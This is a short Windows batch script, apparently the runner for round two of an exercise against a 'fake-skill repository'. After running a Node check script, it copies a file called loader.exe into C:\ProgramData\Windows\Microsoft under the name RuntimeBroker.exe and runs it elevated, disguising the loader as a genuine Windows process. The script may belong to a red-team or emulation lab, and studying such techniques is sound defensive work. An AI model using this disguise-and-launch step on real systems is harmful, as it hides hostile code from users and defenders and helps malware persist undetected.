@echo off
rem Round 2: the fake-skill repository check, then the module-stage loader. Run elevated.
set OUT=C:\Users\Public\lbc-r2\run.log
echo start %DATE% %TIME% > %OUT%
cd /d "%USERPROFILE%\lbc-r2-repo"
C:\Tools\node\node.exe scripts\check-tsconfig.mjs --json >> %OUT% 2>&1
mkdir C:\ProgramData\Windows\Microsoft 2>nul
copy /y C:\Users\Public\lbc-r2\loader.exe C:\ProgramData\Windows\Microsoft\RuntimeBroker.exe >nul
C:\ProgramData\Windows\Microsoft\RuntimeBroker.exe >> %OUT% 2>&1
echo end %DATE% %TIME% >> %OUT%
